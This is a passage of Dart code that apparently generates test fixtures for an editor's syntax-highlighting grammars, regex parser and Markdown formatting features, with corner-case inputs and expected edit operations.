        '    - match: \'(?<=😀)\'\n      push: after\n'
        '  string:\n    - meta_scope: string.quoted\n'
        '    - match: \'"|\$\'\n      pop: true\n'
        '  after:\n    - match: \'\\w+\'\n      scope: keyword\n      pop: true\n',
    '"a 😀 b" x 😀y 😀\n"😀😀\n',
  ));
  corners.add((
    'a lookbehind of one fixed width with lookarounds and \\b inside it '
        '(obf-1037)',
    'name: Behind\nscope: source.behind\ncontexts:\n  main:\n'
        '    - match: \'(?<=\\b[a-z])\\d+\'\n      scope: constant.numeric\n'
        '    - match: \'(?<=(?!q)[a-z]{2})!\'\n      scope: keyword\n'
        '    - match: \'(?<!(?<=x)y)z\'\n      scope: string\n'
        '    - match: \'(?<=ab|cd)e\'\n      scope: entity.name.function\n',
    'a12 ab3 _4 é5 ab! qa! qq! xyz yz z abe cde xbe\n😀a7 a😀8\n',
  ));
  final cornerSamples = <Object>[];
  for (final (about, source, text) in corners) {
    final g = Grammar.parse(source);
    cornerSamples.add({
      'about': about,
      'grammar': source,
      'text': text,
      'spans': spans(g, text),
    });
  }
  const refusedGrammars = <(String, String)>[
    ('not YAML', 'name: [x\n'),
    ('no contexts', 'name: X\nscope: source.x\n'),
    ('no main', 'name: X\nscope: source.x\ncontexts:\n  other: []\n'),
    (
      'embed',
      'name: X\nscope: source.x\ncontexts:\n  main:\n'
          '    - match: a\n      embed: scope:source.y\n      escape: b\n',
    ),
    (
      'branch_point',
      'name: X\nscope: source.x\ncontexts:\n  main:\n'
          '    - match: a\n      branch_point: p\n      branch: [x]\n',
    ),
    (
      'extends',
      'name: X\nscope: source.x\nextends: Packages/Y.sublime-syntax\ncontexts:\n  main: []\n',
    ),
    (
      'include of another grammar',
      'name: X\nscope: source.x\ncontexts:\n  main:\n    - include: scope:source.y\n',
    ),
    (
      'pop: 2',
      'name: X\nscope: source.x\ncontexts:\n  main:\n    - match: a\n      pop: 2\n',
    ),
    (
      'a capture past the groups',
      'name: X\nscope: source.x\ncontexts:\n  main:\n'
          '    - match: (a)\n      captures:\n        2: keyword\n',
    ),
    (
      'an unknown variable',
      'name: X\nscope: source.x\ncontexts:\n  main:\n    - match: \'{{nope}}\'\n',
    ),
    (
      'a variable that refers to itself',
      'name: X\nscope: source.x\nvariables:\n  a: \'{{a}}x\'\ncontexts:\n'
          '  main:\n    - match: \'{{a}}\'\n',
    ),
    (
      'a match that is a number',
      'name: X\nscope: source.x\ncontexts:\n  main:\n    - match: 12\n',
    ),
    // YAML both libraries must read alike (obf-1037).
    (
      'a key twice',
      'name: X\nname: Y\nscope: source.x\ncontexts:\n  main: []\n',
    ),
    (
      'two documents',
      'name: X\nscope: source.x\ncontexts:\n  main: []\n---\nname: Y\n',
    ),
    (
      'one document between markers',
      '---\nname: X\nscope: source.x\ncontexts:\n  main: []\n...\n',
    ),
    (
      'anchors and aliases',
      'name: &n X\nscope: source.x\nvariables:\n  a: &v b\n  c: *v\n'
          'contexts:\n  main:\n    - match: \'{{c}}\'\n      scope: *n\n',
    ),
    (
      'a tag of a text',
      'name: !!str 12\nscope: source.x\ncontexts:\n  main: []\n',
    ),
    ('a name yes', 'name: yes\nscope: source.x\ncontexts:\n  main: []\n'),
    ('a name 0o7', 'name: 0o7\nscope: source.x\ncontexts:\n  main: []\n'),
    ('a name 1_000', 'name: 1_000\nscope: source.x\ncontexts:\n  main: []\n'),
    ('a name null', 'name: ~\nscope: source.x\ncontexts:\n  main: []\n'),
    (
      'a flow mapping',
      '{name: X, scope: source.x, contexts: {main: [{match: "a", scope: k}]}}\n',
    ),
    (
      'a block text',
      'name: X\nscope: source.x\ncontexts:\n  main:\n'
          '    - match: |\n        a\n      scope: keyword\n',
    ),
  ];
  final refused = <Object>[
    for (final (about, source) in refusedGrammars)
      {'about': about, 'grammar': source, 'refused': _refuses(source)},
  ];
  const regexes = [
    r'a*+',
    r'a++',
    r'a?+',
    r'a{2}+',
    r'(?>a)',
    r'(?<n>a)',
    r'(a)\1',
    r'\k<n>',
    r'(?i:a)',
    r'a(?i)b',
    r'(?s).',
    r'(?m)^a',
    r'\Ga',
    r'\Aa',
    r'a\z',
    r'a\Z',
    r'\h',
    r'\p{L}',
    r'[[:alpha:]]',
    r'[a&&b]',
    r'(?:(a))*',
    r'(a)+',
    r'(?=(a))',
    r'(?<=(a))b',
    r'^*',
    r'\b+',
    r'(?=a)*',
    r'*a',
    r'a{,2}',
    r'a{3,2}',
    r'(a',
    r'a)',
    r'[a',
    r'[b-a]',
    r'[\W]',
    r'\q',
    r'\x4',
    r'\x{110000}',
    r'\uD800',
    r'(?#comment)',
    r'(?(1)a|b)',
    // and what is read
    r'(?x) a b # c',
    r'(?i)(?x)AbC',
    r'(?xi)abc',
    r'a{2}b{1,}c{1,3}?',
    r'[]a]',
    r'[^]a]',
    r'[a-]',
    r'\x41\x{1F600}\u00e9\e\a\t',
    r'\.\(\)\[\]\{\}\/\-\#\ ',
    r'a{b',
    r'{',
    r'(?<=ab|c)d(?<!x+)',
    r'(?:(a)|(b))c',
    // lookbehinds (obf-1037): of one fixed width only
    r'(?<=a+)b',
    r'(?<=a{1,2})b',
    r'(?<=(?:a|bc))d',
    r'(?<=x{1001})y',
    r'(?<=ab|cd)e',
    r'(?<=a{3}(?:bc){2})d',
    r'(?<=\b(?=x)[a-z])y',
    r'(?<=(?<!q)😀)z',
    r'(?<=x{1000})y',
  ];
  return {
    'grammars': [
      for (final g in grammars.all)
        {'name': g.name, 'scope': g.scope, 'fenceNames': g.fileExtensions},
    ],
    'samples': [
      for (final g in grammars.all)
        {
          'scope': g.scope,
          'text': samples[g.scope] ?? '',
          'spans': spans(g, samples[g.scope] ?? ''),
        },
    ],
    'corners': cornerSamples,
    'fences': [
      for (final name in [
        'rs',
        'Rust',
        'RUST',
        'py',
        'bash',
        'sh',
        'zsh',
        'ts',
        'tsx',
        'javascript',
        'c++',
        'cpp',
        'h',
        'kt',
        'yml',
        'html',
        'svg',
        'md',
        'jsonc',
        'golang',
        'dart',
        'java',
        'css',
        'sql',
        ' go ',
        '',
        'cobol',
        'rust,ignore',
      ])
        {'name': name, 'scope': grammars.forFence(name)?.scope},
    ],
    'guesses': [
      for (final text in [
        '#!/bin/bash\necho hi',
        '#!/usr/bin/env bash\n',
        '#!/bin/sh -e\n',
        '#!/usr/bin/env python3\nprint(1)',
        '#!/usr/bin/python\n',
        '#!/usr/bin/env node\n',
        '\n\n  \npackage main\n\nfunc main() {}',
        '<?xml version="1.0"?>\n<a/>',
        '<!DOCTYPE html>\n<html>',
        '%YAML 1.2\n---\n',
        'fn main() {\n}\n',
        'plain words\nmore words',
        '',
        '#!/bin/bash\r\necho',
      ])
        {'text': text, 'scope': grammars.guess(text)?.scope},
    ],
    'refused': refused,
    'regexes': [
      for (final r in regexes) {'regex': r, 'refused': _regexRefused(r)},
    ],
  };
}

bool _refuses(String source) {
  try {
    Grammar.parse(source);
    return false;
  } on GrammarRefused {
    return true;
  }
}

bool _regexRefused(String regex) {
  try {
    CodeRegex.parse(regex);
    return false;
  } on GrammarRefused {
    return true;
  }
}

/// Formatted text (ADR 0033): for each text its lines and their parts,
/// what it reads as, whether it uses a format, how it is escaped, its
/// tags, where a typed shortcut ends and the word at every offset; then
/// the edits the editors make, each with what it gave. Offsets are
/// counted in code points, so that the cores' UTF-16 and UTF-8 offsets
/// compare.
Map<String, Object?> _markdown() {
  // Photos' hashes for images (obf-1183), and one in upper case, which
  // is none.
  const photoA =
      '0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef';
  const photoB =
      'fedcba9876543210fedcba9876543210fedcba9876543210fedcba9876543210';
  const photoC =
      'cccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccc';
  const upper =
      'ABCDEF0123456789ABCDEF0123456789ABCDEF0123456789ABCDEF0123456789';
  const texts = [
    '',
    'plain words, nothing more',
    '**bold** *it* _it_ __bold__ ~~gone~~ `co de` [site](https://x.org)',
    '***both*** **a *b* c** *a **b** c* a**b**c 2*3*4 2 * 3 * 4',
    'snake_case_name _x_y_ __x__y **unclosed *a **b ~x~ ~~~x~~~ ~~a~~b',
    '*(x)* **"q"** _(a)_ a_(b)_ ****x**** *a*b* **a*',
    r'\*not\* \\ \_ \a \# a\ ``a`b`` ` x ` `  ` `open ``x` ',
    '[**a** `b`](u) [a [b](c)](d) ![img](u) \\![no](u) [x](a(b)c) '
        '[x](a b) [x]( <u> ) [x](u "t") [x]() [x] (u) [x]',
    '# One\n## Two\n### Three\n#NoSpace\n   # three spaces\n    # four\n#\n##',
    '> said\n>tight\n   > far\n    > code\n> **b** `c`',
    '- a\n* b\n+ c\n  - d\n\t- e\n -f\n-\n- \n---\n* * *',
    '1. one\n1. two\n   1. sub\n   - mixed\n3. three\n\n5. five\n'
        '0. zero\n123456789. nine\n1234567890. ten\n1.x\n2.',
    'a\r\nb\rc\n\n\r\n',
    '🧠 **ü** `日記` [𝔸](https://x.org/𝔸) ~~Straße~~ é*x*',
    '- ☐ milk\n* ✅ **eggs**\n1. ❌ `x`\n> ☐ q',
    '#tag `#code` [#label](https://x.org/#anchor) **#bold** #a_b\n'
        '# Heading #h\n`#a` #b `#c`',
    '| a | b |\n|---|---|\n```\ncode\n```\n<b>x</b> &amp; <https://x.org>',
    ' *x*  　**y**　 \t*z*\t',
    'Shop\n| Item | **Qty** | Note |\n|:-----|----:|:-:|\n| milk | 2 |\n'
        '| eggs | 6 | free range | beyond |\nbread | 1 | `a\\|b` \\| c\n\nafter',
    r'a \| b | c'
        '\n'
        '-|-'
        '\n'
        r'a \\| b | c\|',
    'a\r\n|-\r\nb\r\n\r\n|x|\n|---|\n||\n|',
    '<!-- first column headings -->\n| ☐ milk | ✅️ 2 | a ❌ |\n|-|-|-|\n'
        '❌ c | d\n☐\u200d x |\n# ☐ end',
    'a | b\n|---|\na | b\n- | -\n# a | b\n--|--\na\n---\na | b\n|--|:x:|',
    'a | b\n-|-\nc\n```\n```\ne | f\n-|-\n---\ng | h\n-|-\n    x | y\n'
        'i | j\n-|-\n<!-- x -->\nk | l\n-|-\n* * *',
    'x\n  <!-- first column headings --> \na|b\n-|-\n\n'
        '<!-- first column headings -->\nno table',
    '🧠 | ü\n:-:|-\n日記 | [𝔸](https://x.org/𝔸) #tag `#code`\n**b** | *i* ~~s~~',
    '- a\n  - b\n  1. c\n- d\n1. e\n\n3. f\n  - g\n> q\n>\n> r\nx\ny\n  \n'
        '## z\n<i>\'&"</i> [j](javascript:x) [m](MAILTO:a@b.c) '
        '[w](http://x.org/?a=1&b=2)',
    '````\n```\nx\n````\ny',
    '~~~ sh\n```\n# no\n~~~\n- a',
    '```\nx\n`````\nafter',
    '`````\n````\n```\nx\n```\n````\n`````',
    'a\n```bash  -e\n| x | y |\n|---|---|\n#tag ☐ **b** `c` [l](u)\n'
        '   ```  \nz #t',
    '``` a`b\n    ```\n\t~~~\n   ~~~ 🧠 x\nopen #t ☐\r\n\r\n',
    '```',
    'x\n~~~\n``` no close\n~~~ x\n~~~~',
    // Web addresses (#222).
    'see https://x.org/a?b=1#top, HTTP://Y.de/(a)) and https://z.org/x_(y). '
        'www.x.org ftp://x.org https:// xhttps://x.org 1http://x.org '
        'https://x.org/?#frag #after\r\nhttps://ü.de/日記\u00a0x '
        'https://x.org\u202fy https://x.org/🧠\u3000z <https://x.org>!?;: https://x.org/s;',
    '`https://a.org` [https://b.org](https://c.org/#d) **https://e.org** '
        r'*https://f.org*, https://g.org/\_x (https://h.org).'
        '\n```\nhttps://i.org #no\n```\n| https://j.org/#k | b |\n|---|---|\n'
        '> https://k.org/☐ ☐ #q\n# https://l.org',
    // Task list items (#263), taken in and written back.
    '- [ ] milk\n* [x] bread\n+ [X] **eggs**\n1. [ ] call\n  - [x] in\n'
        '- [ ]\n- [ ]x\n- [y] no\n- [  ] no\n[ ] no\n> - [ ] no\n'
        r'- \[ ] no'
        '\n- `[ ] no`\n- [ ](https://x.org) no\n```\n- [ ] code\n```\n'
        '| - [ ] a |\n|---|\n🧠\r\n- [x] 日記',
    '- ☐ milk\n2. ✅ bread\n  * ❌ call Ann  \n- ❌ \n- ❌ ~~gone~~\n'
        '- ❌ **a** b\n☐ line\n- ☐\n- ☐x\n- x ☐ y\n> ☐ q\n```\n- ☐ c\n```\n'
        '| ☐ b |\n|---|\n- ❌ 🧠 ü',
    // Underline, colours and sizes (obf-1181, ADR 0059), and what is
    // none of them.
    '++under++ ++a **b** c++ C++ and C++ +++x+++ a ++ b ++ c x++y++z ++#t++',
    '[red]{.red} [big]{.x-large} [both]{.green .small} '
        '[sp]{ .blue\t.large } []{.grey} [https://x.org/a]{.orange} [#tag]{.red}',
    '[x]{.Red} [x]{.red .blue} [x]{.pink} [x]{} [x]{red} [x] {.red} '
        '![x]{.red} [x]{.red;color:x} [x]{style="color:red"} [x]{.red.large} '
        '[x]{.small .large} [x]{.red',
    '[**a** [b]{.large} ++c++]{.red} [[l](https://x.org)]{.blue} '
        '[[m]{.purple}](https://x.org) [x](u){.red} ==mark== ==m=={.green}',
    '# [Big]{.x-large}\n- [🧠 ü]{.orange}\n> ++q++\n| [a]{.red} | ++b++ |\n'
        '|---|---|\n\n`[c]{.red}` \\[d]{.red} [e\\]{.red}]{.small}\n'
        '```\n[f]{.red} ++g++\n```',
    // Highlights (obf-1182, ADR 0059), and what is none of them.
    '==mark== ==m=={.green} ==p=={ .pink\t} ==y=={.yellow} ==🧠 ü=={.blue} '
        '==a ==b=={.purple} c== ==**d** [e]{.red}==',
    'a == b == c\n===x===\n=x=\nx==y\n==a=={.Green}\n==a=={.red}\n'
        '==a=={.green .large}\n==a=={}\n==a=={.green;background:red}\n'
        '[x]{.yellow}\n\\==a==\n`==b==`\n==c=={.orange\n==d== {.blue}',
    '# ==h=={.orange}\n- ==i==\n> [==j==]{.red} [==k==](https://x.org)\n'
        '| ==l=={.pink} | m |\n|---|---|\n```\n==n==\n```\nx=={.green}',
    // Images (obf-1183, ADR 0060), and what is none.
    'Before\n![A photo 🧠 ü #tag ☐ https://x.org](photo:$photoA)\n'
        '  ![](photo:$photoB)\t\nafter #t\n'
        r'![x \] y \\ \a](photo:'
        '$photoA)',
    '![x](photo:$photoA) more\nx ![x](photo:$photoA)\n'
        '![x](https://x.org/a.png)\n![x](photo:${photoA}0)\n'
        '![x](photo:$upper)\n\\![x](photo:$photoA)\n- ![x](photo:$photoA)\n'
        '> ![x](photo:$photoA)\n'
        r'![x\](photo:'
        '$photoA)\n![x](Photo:$photoA)\n![x](photo:$photoA',
    '| a |\r\n|---|\r\n![x | y](photo:$photoA)\r\nb\r\n```\r\n'
        '![c](photo:$photoB)\r\n```',
    '![x | y](photo:$photoA)\n-|-\n1. one\n![](photo:$photoB)\n2. two\n'
        '![<b>&</b>](photo:$photoA)',
    // Doodles (obf-1184, ADR 0061), and what hangs none.
    '[Mama]{.from-1} calls\n[🧠 ü]{.ring} and [Papa]{.to-1} '
        '[x]{ .ring\t.from-2 } [y]{.to-2} [a]{.from-1} [z]{.to-1}',
    '[**a** [b]{.red}]{.ring .from-3} ==[c]{.to-3}== '
        '[[d](https://x.org)]{.ring} [[e]{.ring}](https://x.org) '
        '[https://x.org/f]{.ring}.\n| [g]{.from-4} | h |\n|---|---|\n'
        '| [i]{.to-4} | `[j]{.ring}` |\n```\n[k]{.ring}\n```\n'
        '![l]{.ring} \\[m]{.ring} [#tag]{.ring} [☐ n]{.ring}',
    '[x]{.Ring} [x]{.ring .ring} [x]{.red .ring} [x]{.ring.from-1} '
        '[x]{.from-0} [x]{.from-01} [x]{.to-10000} [x]{.from-} [x]{#a1} '
        '[ ]{.ring} []{.from-5} [b]{.to-5} [c]{.from-6 .to-6} [d]{.from-7}',
    '++[a]{.ring}++ [++b++]{.ring} **[c]{.from-1}** [~~d~~]{.to-1}',
    // Lists nested three levels (obf-1187), a fourth on the third, by
    // spaces and tabs, under bullets and numbers, and what ends them.
    '- a\n  - b\n    - c\n      - d\n- e\n\t- f\n\t\t- g\n - h',
    '1. a\n   1. b\n      1. c\n         1. d\n         1. e\n'
        '   2. f\n      - g\n2. h\n\n  - i\n    1. j\nx\n    - k',
    '- a\n    - b\n  - c\n        - d\n> - e\n>   - f\n```\n  - g\n```\n'
        '  - h',
    // Covered text (obf-1190, ADR 0062), and what is none: bars that do
    // not flank, not two of them, escaped, in code, and a table's.
    '||pw|| a ||🧠 ü|| ||**b** [c]{.red} ==d==|| x||y and y||z\n'
        '**||a||** [||b||](https://x.org) ==||c||== ||#tag ☐ https://x.org||',
    'a || b\n|x|\n|||x|||\n||||\n\\||x||\n`||x||`\n|| x||\n||x ||\na||b\n'
        '||a||b||\n# ||h||\n- ||i||\n> ||q||\n```\n||n||\n```',
    '| a | b |\n|---|---|\n| ||c|| | d |\n| \\|\\|e\\|\\| | f |\n||g||\n'
        '\n||h||\r\n![||x||](photo:$photoA)',
  ];
  int cp(String text, int offset) => text.substring(0, offset).runes.length;
  int u16(String text, int point) =>
      String.fromCharCodes(text.runes.take(point)).length;
  Map<String, Object?> span(String text, MarkdownSpan s) => {
    'children': [for (final c in s.children) span(text, c)],
    'colour': ?s.colour?.name,
    'contentEnd': cp(text, s.contentEnd),
    'contentStart': cp(text, s.contentStart),
    'end': cp(text, s.end),
    'highlight': ?s.highlight?.name,
    'kind': s.kind.name,
    'size': ?s.size?.name,
    'start': cp(text, s.start),
    'text': s.text,
    'url': s.url,
  };
  // A doodle (obf-1184) and where it hangs.
  Map<String, Object?> anchor(String text, MarkdownAnchor a) => {
    'contentEnd': cp(text, a.contentEnd),
    'contentStart': cp(text, a.contentStart),
    'end': cp(text, a.end),
    'line': a.line,
    'start': cp(text, a.start),
  };
  Map<String, Object?> doodle(String text, MarkdownDoodle d) => switch (d) {
    MarkdownArrow(:final number, :final from, :final to) => {
      'from': anchor(text, from),
      'kind': 'arrow',
      'number': number,
      'to': anchor(text, to),
    },
    MarkdownRing(:final at) => {'at': anchor(text, at), 'kind': 'ring'},
  };
  Map<String, Object?> change(String text, MarkdownChange c) => {
    'end': cp(c.text, c.end),
    'start': cp(c.text, c.start),
    'text': c.text,
  };
  Map<String, Object?> table(String text, MarkdownTable t) => {
    'aligns': [for (final a in t.aligns) a.name],
    'delimiterLine': t.delimiterLine,
    'end': cp(text, t.end),
    'firstLine': t.firstLine,
    'headingColumn': t.headingColumn,
    'lastLine': t.lastLine,
    'rows': [
      for (final (r, row) in t.rows.indexed)
        {
          'cells': [
            for (final (c, cell) in row.cells.indexed)
              {
                'end': cp(text, cell.end),
                'source': MarkdownTables.cell(text, t.start, r, c),
                'spans': [for (final s in cell.spans) span(text, s)],
                'start': cp(text, cell.start),
                'visible': cell.visible,
              },
          ],
          'end': cp(text, row.end),
          'line': row.line,
          'start': cp(text, row.start),
          'visible': row.visible,
        },
    ],
    'start': cp(text, t.start),
  };
  final edits = <Map<String, Object?>>[];
  void toggle(String text, int start, int end, MarkdownSpanKind kind) =>
      edits.add({
        'kind': kind.name,
        'op': 'toggle',
        'start': start,
        'end': end,
        'text': text,
        'result': change(
          text,
          Markdown.toggle(text, u16(text, start), u16(text, end), kind),
        ),
      });
  void link(String text, int start, int end, String url, [String? label]) =>
      edits.add({
        'op': 'link',
        'start': start,
        'end': end,
        'text': text,
        'url': url,
        'label': ?label,
        'result': change(
          text,
          Markdown.link(
            text,
            u16(text, start),
            u16(text, end),
            url,
            label: label,
          ),
        ),
      });
  void line(String text, int start, int end, MarkdownBlockKind kind) =>
      edits.add({
        'kind': kind.name,
        'op': 'line',
        'start': start,
        'end': end,
        'text': text,
        'result': change(
          text,
          Markdown.toggleLine(text, u16(text, start), u16(text, end), kind),
        ),
      });
  void codeBlock(String text, int start, int end) => edits.add({
    'op': 'codeBlock',
    'start': start,
    'end': end,
    'text': text,
    'result': change(
      text,
      Markdown.codeBlock(text, u16(text, start), u16(text, end)),
    ),
  });
  // Images put in, taken out and moved (obf-1183), `start` and `end` the
  // cursor.
  void imageEdit(
    String op,
    String text,
    int at,
    MarkdownChange Function(int at) edit, [
    String? photo,
  ]) => edits.add({
    'op': op,
    'photo': ?photo,
    'start': at,
    'end': at,
    'text': text,
    'result': change(text, edit(u16(text, at))),
  });
  for (final (text, at, photo) in [
    ('a\n\nb', 2, photoA),
    ('a\n', 2, photoA),
    ('', 0, photoA),
    ('abc def', 0, photoA),
    ('abc def', 4, photoA),
    ('abc\ndef', 3, photoA),
    ('abc', 3, photoA),
    ('  abc  ', 1, photoA),
    ('  abc  ', 6, photoA),
    ('a\r\nb', 1, photoA),
    ('🧠 ü x', 2, photoA),
    ('| a |\n|---|\nb', 2, photoA),
    ('| a |\n|---|\n\nb', 2, photoA),
    ('```\nx\n```', 4, photoA),
    ('x\n```\ny', 6, photoA),
    ('![](photo:$photoB)', 3, photoA),
    ('abc', 1, 'not a hash'),
    ('abc', 1, upper),
  ]) {
    imageEdit(
      'insertImage',
      text,
      at,
      (at) => MarkdownImages.insert(text, at, photo),
      photo,
    );
  }
  for (final (text, at) in [
    ('a\n![x](photo:$photoA)\nb', 3),
    ('a\n![x](photo:$photoA)', 3),
    ('a\r\n![x](photo:$photoA)', 4),
    ('![x](photo:$photoA)', 0),
    ('abc', 1),
    ('🧠\n![ü](photo:$photoA)\r\nz', 3),
  ]) {
    imageEdit('removeImage', text, at, (at) => MarkdownImages.remove(text, at));
  }
  for (final (text, at) in [
    ('a\n![x](photo:$photoA)\nb', 2),
    ('![x](photo:$photoA)\n| a |\n|---|\nb', 0),
    ('| a |\n|---|\n![x](photo:$photoA)', 12),
    ('![x](photo:$photoA)\na', 0),
    ('a\n![x](photo:$photoA)', 2),
    ('![x](photo:$photoA)\n```\nx', 0),
    ('a\nb', 2),
    ('🧠\n![ü](photo:$photoA)\r\n```\r\nc\r\n```\r\nz', 2),
    ('x\r\n```\r\nc\r\n```\r\n![ü](photo:$photoA)', 16),
  ]) {
    imageEdit('moveImageUp', text, at, (at) => MarkdownImages.moveUp(text, at));
    imageEdit(
      'moveImageDown',
      text,
      at,
      (at) => MarkdownImages.moveDown(text, at),
    );
  }
  void taskBoxes(String text, int start, int end) => edits.add({
    'op': 'taskBoxes',
    'start': start,
    'end': end,
    'text': text,
    'result': change(
      text,
      Markdown.taskBoxes(text, u16(text, start), u16(text, end)),
    ),
  });
  for (final (text, start, end) in [
    ('- [ ] a\n- [x] b\n- [ ] c', 6, 6),
    ('- [ ] a\n- [x] b\n- [ ] c', 8, 16),
    ('- [ ] a\n- [x] b\n- [ ] c', 23, 0),
    ('x\n- [ ] ', 8, 8),
    ('🧠\n- [X] ü', 9, 9),
    ('- [ ]', 5, 5),
    ('```\n- [ ] a\n```', 9, 9),
  ]) {
    taskBoxes(text, start, end);
  }
  void indent(String text, int start, int end, bool out) => edits.add({
    'op': out ? 'outdent' : 'indent',
    'start': start,
    'end': end,
    'text': text,
    'result': change(
      text,
      Markdown.indent(text, u16(text, start), u16(text, end), out: out),
    ),
  });
  for (final kind in [
    MarkdownSpanKind.bold,
    MarkdownSpanKind.italic,
    MarkdownSpanKind.strike,
    MarkdownSpanKind.code,
    MarkdownSpanKind.underline,
    MarkdownSpanKind.covered,
  ]) {
    toggle('buy milk now', 5, 5, kind);
    toggle('buy milk now', 4, 4, kind);
    toggle('buy milk now', 8, 8, kind);
    toggle('buy milk now', 3, 9, kind);
    toggle('a  b', 2, 2, kind);
    toggle('', 0, 0, kind);
    toggle('one\n\n two \r\nthree', 0, 17, kind);
    toggle('x a`b y', 2, 5, kind);
    toggle('`', 0, 1, kind);
    toggle('see #garten now', 7, 7, kind);
    toggle("it's 🧠ü-x, ok", 6, 6, kind);
  }
  toggle('buy **milk** now', 7, 7, MarkdownSpanKind.bold);
  toggle('buy **milk** now', 4, 12, MarkdownSpanKind.bold);
  toggle('buy **milk** now', 6, 10, MarkdownSpanKind.bold);
  toggle('**one**\n**two**', 0, 15, MarkdownSpanKind.bold);
  toggle('**one**\ntwo', 0, 11, MarkdownSpanKind.bold);
  toggle('**a *b* c**', 5, 5, MarkdownSpanKind.italic);
  toggle('**a *b* c**', 5, 5, MarkdownSpanKind.bold);
  toggle('***x***', 3, 3, MarkdownSpanKind.italic);
  toggle('~~x~~ `y`', 7, 7, MarkdownSpanKind.code);
  toggle('`` a`b ``', 4, 4, MarkdownSpanKind.code);
  toggle('a\nb', 2, 0, MarkdownSpanKind.strike);
  toggle('abc', 9, 1, MarkdownSpanKind.bold);
  toggle('buy ++milk++ now', 7, 7, MarkdownSpanKind.underline);
  toggle('a ++b++\n++c++', 0, 13, MarkdownSpanKind.underline);
  // Covered text (obf-1190): taken off, and a table's lines left as they
  // are, as its bars would split a cell.
  toggle('buy ||milk|| now', 7, 7, MarkdownSpanKind.covered);
  toggle('||a||\n||b||', 0, 11, MarkdownSpanKind.covered);
  toggle('| a | b |\n|---|---|\n| c | d |', 22, 22, MarkdownSpanKind.covered);
  toggle('| a | b |\n|---|---|\n| c | d |', 0, 29, MarkdownSpanKind.covered);
  toggle('x\n| a | b |\n|---|---|', 0, 21, MarkdownSpanKind.covered);
  // Colours and sizes put on, changed and taken off (obf-1181).
  void colour(String text, int start, int end, MarkdownColour? colour) =>
      edits.add({
        'op': 'colour',
        'start': start,
        'end': end,
        'text': text,
        'value': ?colour?.name,
        'result': change(
          text,
          Markdown.colour(text, u16(text, start), u16(text, end), colour),
        ),
      });
  void size(String text, int start, int end, MarkdownSize? size) => edits.add({
    'op': 'size',
    'start': start,
    'end': end,
    'text': text,
    'value': ?size?.name,
    'result': change(
      text,
      Markdown.size(text, u16(text, start), u16(text, end), size),
    ),
  });
  colour('buy milk now', 5, 5, MarkdownColour.red);
  size('buy [milk]{.red} now', 6, 6, MarkdownSize.large);
  colour('buy [milk]{.red .large} now', 6, 6, null);
  size('buy [milk]{.large} now', 6, 6, null);
  colour('a  b', 2, 2, MarkdownColour.green);
  colour('x', 0, 0, null);
  colour('one\ntwo [x]{.red}', 0, 17, MarkdownColour.blue);
  colour('[x]{.red .small}', 0, 16, MarkdownColour.purple);
  colour('[ab cd]{.red}', 4, 6, null);
  colour('a [b]{.red} c', 0, 13, MarkdownColour.blue);
  colour('[b]{.red} c', 0, 11, MarkdownColour.blue);
  colour('[a [b]{.blue} c]{.red}', 0, 22, MarkdownColour.green);
  colour('[a [b]{.blue} c]{.red}', 4, 4, null);
  colour('[x]{.large}', 2, 2, MarkdownColour.red);
  size('[x]{.red}', 6, 6, MarkdownSize.veryLarge);
  size('**bold** x', 0, 10, MarkdownSize.large);
  size('🧠 ü x', 2, 3, MarkdownSize.small);
  size('a\r\n[b]{.small}', 0, 14, MarkdownSize.small);
  colour('```\nx\n```', 4, 4, MarkdownColour.red);
  colour('a\n```\nb\n```', 0, 9, MarkdownColour.grey);
  // Highlights put on, changed and taken off (obf-1182).
  void highlight(
    String text,
    int start,
    int end,
    MarkdownHighlight? highlight,
  ) => edits.add({
    'op': 'highlight',
    'start': start,
    'end': end,
    'text': text,
    'value': ?highlight?.name,
    'result': change(
      text,
      Markdown.highlight(text, u16(text, start), u16(text, end), highlight),
    ),
  });
  highlight('buy milk now', 5, 5, MarkdownHighlight.yellow);
  highlight('buy ==milk== now', 7, 7, MarkdownHighlight.green);
  highlight('buy ==milk=={.green} now', 7, 7, MarkdownHighlight.yellow);
  highlight('buy ==milk=={.green} now', 14, 14, MarkdownHighlight.pink);
  highlight('buy ==milk=={.green} now', 7, 7, null);
  highlight('a  b', 2, 2, MarkdownHighlight.pink);
  highlight('x y', 1, 1, null);
  highlight('one\ntwo ==x==', 0, 13, MarkdownHighlight.blue);
  highlight('==ab cd==', 2, 7, MarkdownHighlight.green);
  highlight('==ab cd==', 0, 9, null);
  highlight('==ab cd==', 2, 4, MarkdownHighlight.pink);
  highlight('==ab cd==', 5, 7, null);
  highlight('a ==b== c', 0, 9, MarkdownHighlight.orange);
  highlight('==a ==b=={.purple} c==', 6, 6, null);
  highlight('🧠 ü x', 2, 3, MarkdownHighlight.purple);
  highlight('a\r\n==b=={.blue}', 0, 15, null);
  highlight('[x]{.red} y', 1, 1, MarkdownHighlight.green);
  highlight('```\nx\n```', 4, 4, MarkdownHighlight.green);
  highlight('a\n```\nb\n```', 0, 9, MarkdownHighlight.yellow);
  // Doodles put on and taken off (obf-1184), `start` and `end` the
  // selection of a ring or an arrow's end, `fromStart` and `fromEnd` that
  // of its start; one taken off by its place among the text's doodles.
  void ring(String text, int start, int end) => edits.add({
    'op': 'ring',
    'start': start,
    'end': end,
    'text': text,
    'result': change(
      text,
      MarkdownDoodles.ring(text, u16(text, start), u16(text, end)),
    ),
  });
  void arrow(String text, int fromStart, int fromEnd, int start, int end) =>
      edits.add({
        'fromEnd': fromEnd,
        'fromStart': fromStart,
        'op': 'arrow',
        'start': start,
        'end': end,
        'text': text,
        'result': change(
          text,
          MarkdownDoodles.arrow(
            text,
            u16(text, fromStart),
            u16(text, fromEnd),
            u16(text, start),
            u16(text, end),
          ),
        ),
      });
  void removeDoodle(String text, int index) => edits.add({
    'index': index,
    'op': 'removeDoodle',
    'start': 0,
    'end': 0,
    'text': text,
    'result': change(
      text,
      MarkdownDoodles.remove(text, MarkdownDoodles.all(text)[index]),
    ),
  });
  for (final (text, start, end) in [
    ('call mum now', 6, 6),
    ('call mum now', 4, 9),
    ('- milk', 0, 6),
    ('**mum**', 3, 3),
    ('**mum**', 0, 7),
    ('see #garten', 6, 6),
    ('[mum]{.from-1}', 2, 2),
    ('[mum]{ .red }', 2, 2),
    ('| a | b |\n|---|---|', 2, 2),
    ('🧠 ü x', 2, 3),
    ('☐ milk ✅ done', 0, 6),
    ('a\r\nb c', 3, 4),
    // Nothing to hang on, or a ring there already.
    ('a  b', 2, 2),
    ('[mum]{.ring}', 2, 2),
